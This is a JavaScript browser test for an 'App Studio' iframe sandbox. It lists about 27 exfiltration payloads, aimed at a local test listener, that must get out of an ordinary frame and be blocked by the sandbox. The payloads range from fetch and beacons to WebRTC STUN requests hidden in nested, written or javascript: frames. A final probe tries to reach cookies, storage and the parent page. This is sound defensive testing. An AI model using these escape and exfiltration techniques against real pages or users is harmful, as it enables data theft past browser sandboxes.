/*
 * Attack the App Studio sandbox in a real browser. Each case is an app that tries one way to send
 * data out; its own server must hear nothing. The same attack in an ordinary app frame proves
 * that the attack works, so a pass here means the sandbox stopped it.
 */
import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import { readFileSync } from 'node:fs';
import http from 'node:http';
import { after, before, describe, it } from 'node:test';
import { APP_SANDBOX } from '../../public/os/app-frame.js';
import { USER_APP_SANDBOX, buildSandboxDocument } from '../../public/os/user-apps.js';
import { findChrome, launchChrome, sleep, until } from './chrome.mjs';

const chromePath = findChrome();
const kitFile = (name) => readFileSync(new URL(`../../public/kit/${name}`, import.meta.url), 'utf8');
const KIT = { phyJs: kitFile('phy.js'), appearanceJs: kitFile('appearance.js'), appCss: kitFile('app.css') };

const add = (tag, props) => `document.head.append(Object.assign(document.createElement('${tag}'), ${props}));`;
const click = (props) => `Object.assign(document.createElement('a'), ${props}).click();`;
const stun = (udp) =>
  `const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udp}' }] });` +
  `p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o));`;

const inJs = (value) => JSON.stringify(value).replace(/<\/script/g, '<\\/script');
const frameWith = (js) => inJs(`<iframe srcdoc="${`<script>${js}</script>`.replace(/"/g, '&quot;')}"></iframe>`);

const ATTACKS = {
  fetch: (u) => `fetch('${u}').catch(() => {});`,
  beacon: (u) => `navigator.sendBeacon('${u}', 'x');`,
  image: (u) => `new Image().src = '${u}';`,
  websocket: (u) => `new WebSocket('${u.replace('http', 'ws')}');`,
  'event source': (u) => `new EventSource('${u}');`,
  'remote script': (u) => add('script', `{ src: '${u}' }`),
  'css import': (u) => add('style', `{ textContent: "@import '${u}'" }`),
  // Reading the style makes Chrome load the image even in a tab it is not drawing.
  'css background': (u) =>
    `document.body.style.background = "url('${u}')"; getComputedStyle(document.body).backgroundImage;`,
  prefetch: (u) => add('link', `{ rel: 'prefetch', href: '${u}' }`),
  'link ping': (u) => click(`{ href: '#x', ping: '${u}' }`),
  'form submit': (u) =>
    `const f = Object.assign(document.createElement('form'), { action: '${u}' }); document.body.append(f); f.submit();`,
  'navigating itself': (u) => `location.href = '${u}';`,
  'meta refresh': (u) => add('meta', `{ httpEquiv: 'refresh', content: '0;url=${u}' }`),
  'download link': (u) => click(`{ href: '${u}', download: 'x' }`),
  'nested frame': (u) => add('iframe', `{ src: '${u}' }`).replace('head', 'body'),
  'navigating a blank frame': (u) =>
    `const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.location = '${u}';`,
  'script in a nested frame': (u) =>
    `document.body.append(Object.assign(document.createElement('iframe'), { srcdoc: "<script>fetch('${u}').catch(() => {})<\\/script>" }));`,
  'blob page': (u) =>
    `location.href = URL.createObjectURL(new Blob(["<script>fetch('${u}')<\\/script>"], { type: 'text/html' }));`,
  'data page': (u) => `location.href = "data:text/html,<script>fetch('${u}')<\\/script>";`,
  worker: (u) => `new Worker(URL.createObjectURL(new Blob(["fetch('${u}')"])));`,
  webrtc: (_u, udp) => stun(udp),
  'webrtc in a nested frame': (_u, udp) =>
    `document.body.append(Object.assign(document.createElement('iframe'), { srcdoc: ${JSON.stringify(
      `<script>${stun(udp)}</script>`,
    ).replace(/<\/script/g, '<\\/script')} }));`,
  'webrtc in a frame from innerHTML': (_u, udp) => `document.body.innerHTML = ${frameWith(stun(udp))};`,
  'webrtc in a frame from setAttribute': (_u, udp) =>
    `const f = document.createElement('iframe'); f.setAttribute('srcdoc', ${inJs(`<script>${stun(udp)}</script>`)}); document.body.append(f);`,
  'webrtc in a written frame': (_u, udp) =>
    `const h = ${frameWith(stun(udp))}; document.write(h.slice(0, 4)); document.write(h.slice(4));`,
  'webrtc in a frame from XHR': (_u, udp) =>
    `const x = new XMLHttpRequest(); x.open('GET', URL.createObjectURL(new Blob([${frameWith(stun(udp))}], { type: 'text/html' })));
     x.responseType = 'document'; x.onload = () => document.body.append(x.response.querySelector('iframe')); x.send();`,
  'webrtc in a javascript: frame': (_u, udp) =>
    `const f = document.createElement('iframe'); f.src = 'javascript:' + ${inJs(`${stun(udp)} void 0`)}; document.body.append(f);`,
};

const listen = (server) => new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));

describe('App Studio sandbox', { skip: chromePath ? false : 'set CHROME_PATH to run browser tests' }, () => {
  let chrome;
  let host;
  let origin;
  const pages = new Map();

  before(async () => {
    host = http.createServer((req, res) => {
      res.setHeader('Content-Type', 'text/html');
      res.end(pages.get(req.url) ?? '');
    });
    origin = `http://127.0.0.1:${await listen(host)}`;
    chrome = await launchChrome(chromePath);
  });
  after(async () => {
    await chrome?.close();
    host?.closeAllConnections();
    host?.close();
  });

  async function openFrame(key, srcdoc, sandbox) {
    const quote = (value) => JSON.stringify(value).replace(/</g, '\\u003c');
    pages.set(
      `/${key}`,
      `<body><script>window.messages = []; addEventListener('message', (e) => messages.push(e.data));
       const f = document.createElement('iframe'); f.setAttribute('sandbox', ${quote(sandbox)});
       f.srcdoc = ${quote(srcdoc)}; document.body.append(f);</script>`,
    );
    return chrome.open(`${origin}/${key}`);
  }

  async function attack(index, build, protectedFrame) {
    let hits = 0;
    const web = http.createServer((_req, res) => {
      hits += 1;
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end('');
    });
    const udp = dgram.createSocket('udp4').on('message', () => (hits += 1));
    const port = await listen(web);
    await new Promise((resolve) => udp.bind(0, '127.0.0.1', resolve));
    let page;
    try {
      const js = build(`http://127.0.0.1:${port}/leak`, udp.address().port);
      const app = `<body><script>parent.postMessage('ran', '*'); setTimeout(() => { ${js} }, 50);</script>`;
      page = await openFrame(
        `${protectedFrame ? 'safe' : 'plain'}-${index}`,
        protectedFrame ? buildSandboxDocument(app, KIT) : app,
        protectedFrame ? USER_APP_SANDBOX : APP_SANDBOX,
      );
      await until(() => page.evaluate("window.messages?.includes('ran')"), 'the app to run');
      if (protectedFrame) await sleep(2500);
      else await until(() => hits > 0, 'the attack to work without the sandbox');
      return hits;
    } finally {
      // Always, or one failed attack keeps these sockets open and the test run never ends.
      web.closeAllConnections();
      web.close();
      udp.close();
      await page?.close();
    }
  }

  it('stops every way out that works in an ordinary app frame', async () => {
    const results = [];
    const queue = [...Object.entries(ATTACKS).entries()];
    const worker = async () => {
      for (let next = queue.shift(); next; next = queue.shift()) {
        const [index, [name, build]] = next;
        const [plain, safe] = await Promise.all(
          [false, true].map((isProtected) => attack(index, build, isProtected).catch((err) => err.message)),
        );
        results[index] = { name, plain: typeof plain === 'number' ? 'got out' : plain, safe };
      }
    };
    // A few at a time: small CI machines are too slow to load every page at once.
    await Promise.all(Array.from({ length: 6 }, worker));
    assert.deepEqual(
      results,
      Object.keys(ATTACKS).map((name) => ({ name, plain: 'got out', safe: 0 })),
    );
  });

  it('keeps the app away from storage and the desktop page', async () => {
    const probe = `<body><script>
      const reached = [];
      for (const [name, use] of Object.entries({
        localStorage: () => localStorage.length, indexedDB: () => indexedDB.open('x'), cookie: () => document.cookie,
        parent: () => parent.document.title, top: () => top.document.title, navigateTop: () => { top.location = 'about:blank'; },
      })) try { use(); reached.push(name); } catch {}
      parent.postMessage({ reached }, '*');</script>`;
    const page = await openFrame('reach', buildSandboxDocument(probe, KIT), USER_APP_SANDBOX);
    const reached = await until(() => page.evaluate('window.messages?.find((m) => m.reached)?.reached'), 'the probe');
    assert.deepEqual(reached, []);
  });
});
